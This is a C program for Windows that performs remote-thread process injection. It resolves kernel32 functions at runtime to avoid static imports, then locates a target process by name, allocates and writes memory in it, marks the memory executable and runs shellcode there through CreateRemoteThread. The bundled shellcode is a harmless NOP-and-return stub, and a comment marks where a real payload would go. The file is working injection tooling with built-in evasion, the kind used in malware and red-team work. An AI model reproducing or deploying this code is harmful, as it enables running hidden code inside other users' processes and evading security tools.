#include <stdio.h>
#include <windows.h>
#include <tlhelp32.h>
#include <stdint.h>

// 1. Dynamic API call:

typedef HANDLE (WINAPI* fn_CreateToolhelp32Snapshot_t)(DWORD dwFlags, DWORD dwProcessId);
typedef BOOL (WINAPI* fn_Process32FirstW_t)(HANDLE hSnapshot, LPPROCESSENTRY32W lppe);
typedef BOOL (WINAPI* fn_Process32NextW_t)(HANDLE hSnapshot, LPPROCESSENTRY32W lppe);

typedef HANDLE (WINAPI* fn_OpenProcess_t)(DWORD dwDesiredAccess, BOOL bInheritHandle, DWORD dwProcessId);
typedef HANDLE (WINAPI* fn_CloseHandle_t)(HANDLE hHandle);

typedef LPVOID (WINAPI* fn_VirtualAllocEx_t)(HANDLE hProcess, LPVOID lpAddress, SIZE_T dwSize, DWORD flAllocationType, DWORD flProtect);
typedef BOOL (WINAPI* fn_WriteProcessMemory_t)(HANDLE hProcess, LPVOID lpBaseAddress, LPCVOID lpBuffer, SIZE_T nSize, SIZE_T* lpNumberOfBytesWritten);
typedef BOOL (WINAPI* fn_VirtualProtectEx_t)(HANDLE hProcess, LPVOID lpAddress, SIZE_T dwSize, DWORD flNewProtect, PDWORD lpflOldProtect);
typedef BOOL (WINAPI* fn_VirtualFreeEx_t)(HANDLE hProcess, LPVOID lpAddress, SIZE_T dwSize, DWORD dwFreeType);

typedef HANDLE (WINAPI* fn_CreateRemoteThread_t)(HANDLE hProcess, LPSECURITY_ATTRIBUTES lpThreadAttributes, SIZE_T dwStackSize, LPTHREAD_START_ROUTINE lpStartAddress, LPVOID lpParameter, DWORD dwCreationFlags, LPDWORD lpThreadId);
typedef DWORD (WINAPI* fn_WaitForSingleObject_t)(HANDLE hHandle, DWORD dwMilliseconds);
typedef BOOL (WINAPI* fn_GetExitCodeThread_t)(HANDLE hThread, LPDWORD lpExitCode);

// 2. Function pointer struct:

typedef struct _DYN_API {
    // Toolhelp
    fn_CreateToolhelp32Snapshot_t CreateToolhelp32Snapshot;
    fn_Process32FirstW_t          Process32FirstW;
    fn_Process32NextW_t           Process32NextW;

    // Process/Thread Handles
    fn_OpenProcess_t              OpenProcess;
    fn_CloseHandle_t              CloseHandle;

    // Memory
    fn_VirtualAllocEx_t           VirtualAllocEx;
    fn_WriteProcessMemory_t       WriteProcessMemory;
    fn_VirtualProtectEx_t         VirtualProtectEx;
    fn_VirtualFreeEx_t            VirtualFreeEx;

    // Remote Thread
    fn_CreateRemoteThread_t       CreateRemoteThread;
    fn_WaitForSingleObject_t      WaitForSingleObject;
    fn_GetExitCodeThread_t        GetExitCodeThread;
} DYN_API;

// ─────────────────────────────────────────────
// 3. Resolution Logic
// ─────────────────────────────────────────────

FARPROC ResolveFn(LPCWSTR wszDllName, LPCSTR szFnName) {
    HMODULE hMod = GetModuleHandleW(wszDllName);
    if (!hMod) hMod = LoadLibraryW(wszDllName);
    if (!hMod) return NULL;
    
    FARPROC fn = GetProcAddress(hMod, szFnName);
    if (!fn) printf("[-] Failed to resolve %s\n", szFnName);
    return fn;
}

BOOL InitDynApi(DYN_API* pApi) {
    // Toolhelp32.dll functions are exported by Kernel32 on modern Windows
    pApi->CreateToolhelp32Snapshot = (fn_CreateToolhelp32Snapshot_t)ResolveFn(L"kernel32.dll", "CreateToolhelp32Snapshot");
    pApi->Process32FirstW          = (fn_Process32FirstW_t)ResolveFn(L"kernel32.dll", "Process32FirstW");
    pApi->Process32NextW           = (fn_Process32NextW_t)ResolveFn(L"kernel32.dll", "Process32NextW");

    // Core Process
    pApi->OpenProcess              = (fn_OpenProcess_t)ResolveFn(L"kernel32.dll", "OpenProcess");
    pApi->CloseHandle              = (fn_CloseHandle_t)ResolveFn(L"kernel32.dll", "CloseHandle");

    // Memory
    pApi->VirtualAllocEx           = (fn_VirtualAllocEx_t)ResolveFn(L"kernel32.dll", "VirtualAllocEx");
    pApi->WriteProcessMemory       = (fn_WriteProcessMemory_t)ResolveFn(L"kernel32.dll", "WriteProcessMemory");
    pApi->VirtualProtectEx         = (fn_VirtualProtectEx_t)ResolveFn(L"kernel32.dll", "VirtualProtectEx");
    pApi->VirtualFreeEx            = (fn_VirtualFreeEx_t)ResolveFn(L"kernel32.dll", "VirtualFreeEx");

    // Remote Thread
    pApi->CreateRemoteThread       = (fn_CreateRemoteThread_t)ResolveFn(L"kernel32.dll", "CreateRemoteThread");
    pApi->WaitForSingleObject      = (fn_WaitForSingleObject_t)ResolveFn(L"kernel32.dll", "WaitForSingleObject");
    pApi->GetExitCodeThread        = (fn_GetExitCodeThread_t)ResolveFn(L"kernel32.dll", "GetExitCodeThread");

    // Verify critical functions
    if (!pApi->CreateToolhelp32Snapshot || !pApi->OpenProcess || !pApi->VirtualAllocEx || !pApi->CreateRemoteThread) {
        printf("[-] Critical API resolution failed.\n");
        return FALSE;
    }
    
    printf("[+] All APIs resolved dynamically.\n");
    return TRUE;
}

// ─────────────────────────────────────────────
// 4. Helper: Find PID
// ─────────────────────────────────────────────

DWORD GetProcessPid(DYN_API* pApi, LPCWSTR wszProcessName) {
    HANDLE hSnapshot = pApi->CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnapshot == INVALID_HANDLE_VALUE) {
        printf("[-] Failed to take snapshot! Error: %lu\n", GetLastError());
        return 0;
    }

    PROCESSENTRY32W pe32 = { 0 };
    pe32.dwSize = sizeof(PROCESSENTRY32W);

    if (!pApi->Process32FirstW(hSnapshot, &pe32)) {
        printf("[-] Failed to read first process! Error: %lu\n", GetLastError());
        pApi->CloseHandle(hSnapshot);
        return 0;
    }

    DWORD dwPid = 0;
    do {
        if (_wcsicmp(pe32.szExeFile, wszProcessName) == 0) {
            dwPid = pe32.th32ProcessID;
            break;
        }
    } while (pApi->Process32NextW(hSnapshot, &pe32));

    pApi->CloseHandle(hSnapshot);
    return dwPid;
}

// ─────────────────────────────────────────────
// 5. Injection Logic (Remote Thread)
// ─────────────────────────────────────────────

BOOL Inject(DYN_API* pApi, DWORD dwPid, BYTE* pShellcode, SIZE_T sShellcode) {
    
    // 1. Open Process
    HANDLE hProcess = pApi->OpenProcess(
        PROCESS_VM_OPERATION | PROCESS_VM_WRITE | PROCESS_VM_READ | PROCESS_CREATE_THREAD,
        FALSE, dwPid);
    if (!hProcess) {
        printf("[-] Failed to open process! Error: %lu\n", GetLastError());
        return FALSE;
    }

    // 2. Allocate Memory
    LPVOID lpRemoteAddr = pApi->VirtualAllocEx(hProcess, NULL, sShellcode, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!lpRemoteAddr) {
        printf("[-] Failed to allocate memory! Error: %lu\n", GetLastError());
        pApi->CloseHandle(hProcess);
        return FALSE;
    }
    printf("[+] Allocated memory at %p\n", lpRemoteAddr);

    // 3. Write Shellcode
    SIZE_T sBytesWritten = 0;
    BOOL bWrite = pApi->WriteProcessMemory(hProcess, lpRemoteAddr, pShellcode, sShellcode, &sBytesWritten);
    if (!bWrite) {
        printf("[-] Failed to write bytes! Error: %lu\n", GetLastError());
        pApi->VirtualFreeEx(hProcess, lpRemoteAddr, 0, MEM_RELEASE);
        pApi->CloseHandle(hProcess);
        return FALSE;
    }
    printf("[+] Wrote %zu bytes.\n", sBytesWritten);

    // 4. Change Permissions to RX
    DWORD dwOldProtect;
    BOOL bProtect = pApi->VirtualProtectEx(hProcess, lpRemoteAddr, sShellcode, PAGE_EXECUTE_READ, &dwOldProtect);
    if (!bProtect) {
        printf("[-] Failed to make memory executable! Error: %lu\n", GetLastError());
        pApi->VirtualFreeEx(hProcess, lpRemoteAddr, 0, MEM_RELEASE);
        pApi->CloseHandle(hProcess);
        return FALSE;
    }
    printf("[+] Memory is now executable.\n");

    // 5. Create Remote Thread
    HANDLE hThread = pApi->CreateRemoteThread(
        hProcess,
        NULL,
        0,
        (LPTHREAD_START_ROUTINE)lpRemoteAddr,
        NULL,
        0,
        NULL);

    if (!hThread) {
        printf("[-] Failed to create remote thread! Error: %lu\n", GetLastError());
        pApi->VirtualFreeEx(hProcess, lpRemoteAddr, 0, MEM_RELEASE);
        pApi->CloseHandle(hProcess);
        return FALSE;
    }
    printf("[+] Remote thread created successfully!\n");
    printf("[+] Shellcode is now running under targeted process!\n");

    // 6. Wait for Thread to Finish
    // We wait for the remote thread to complete our shellcode
    // INFINITE is used here, but you can set a timeout if needed
    pApi->WaitForSingleObject(hThread, INFINITE);

    // 7. Get Exit Code (Optional, for debugging)
    DWORD dwExitCode = 0;
    if (pApi->GetExitCodeThread(hThread, &dwExitCode)) {
        printf("[+] Remote thread exited with code: %lu\n", dwExitCode);
    }

    // 8. Cleanup
    pApi->CloseHandle(hThread);
    pApi->VirtualFreeEx(hProcess, lpRemoteAddr, 0, MEM_RELEASE);
    pApi->CloseHandle(hProcess);

    return TRUE;
}

int wmain(int argc, wchar_t* argv[]) {
    LPCWSTR wszTarget = L"notepad.exe";
    
    if (argc > 1) {
        wszTarget = argv[1];
    }

    printf("Started Process Injection (Remote Thread, Dynamic API)..\n");
    printf("Target: %ls\n\n", wszTarget);

    DYN_API api = { 0 };
    if (!InitDynApi(&api)) {
        return 1;
    }

    DWORD dwPid = GetProcessPid(&api, wszTarget);
    if (dwPid == 0) {
        printf("[!] Process not found! Please start the target process first.\n");
        return 1;
    }
    printf("[+] Found process %ls (PID: %lu)\n", wszTarget, dwPid);

    // Example Shellcode: NOP sled + RET
    // In a real scenario, this would be your payload
    BYTE pShellcode[] = {
        0x90, 0x90, 0x90, 0x90,
        0x90, 0x90, 0x90, 0x90,
        0xC3 
    };

    SIZE_T sShellcode = sizeof(pShellcode);

    if (!Inject(&api, dwPid, pShellcode, sShellcode)) {
        printf("[!] Injection was not successful\n");
        return 1;
    }

    printf("\n[+] We did it! Injection complete.\n");
    return 0;
}